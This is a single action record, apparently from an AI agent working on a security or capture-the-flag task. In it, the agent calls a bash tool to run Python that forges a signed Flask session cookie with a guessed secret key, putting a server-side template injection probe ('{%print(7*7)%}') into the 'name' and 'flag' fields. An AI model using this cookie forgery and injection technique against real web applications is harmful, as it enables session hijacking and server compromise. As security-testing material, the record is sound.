# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; 输出伪造的session cookie字符串用于后续HTTP请求","directly_call_identifier":"forge_session_with_template_field","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport itsdangerous\nimport base64\nimport json\n\nsecret_key = 'your_secret_key'\n\n# Flask uses SecureCookieSessionInterface with itsdangerous\n# The serializer is URLSafeTimedSerializer with salt 'cookie-session', sign_size=32, key_derivation='django', digest_method=sha1\nfrom itsdangerous import URLSafeTimedSerializer\nfrom flask.sessions import SecureCookieSessionInterface\n\n# Simpler: use Flask's session serializer directly\nimport flask\napp = flask.Flask(__name__)\napp.secret_key = secret_key\n\nwith app.test_request_context():\n    from flask.sessions import session_interface\n    si = session_interface\n    s = si.get_signing_serializer(app)\n    # Forge session with name field containing SSTI payload\n    session_data = {'user_id': 1, 'name': '{%print(7*7)%}', 'lastname': 'Doe', 'flag': '{%print(7*7)%}'}\n    cookie_value = s.dumps(session_data)\n    print(cookie_value)\n\"\n","timeout":15}}
```

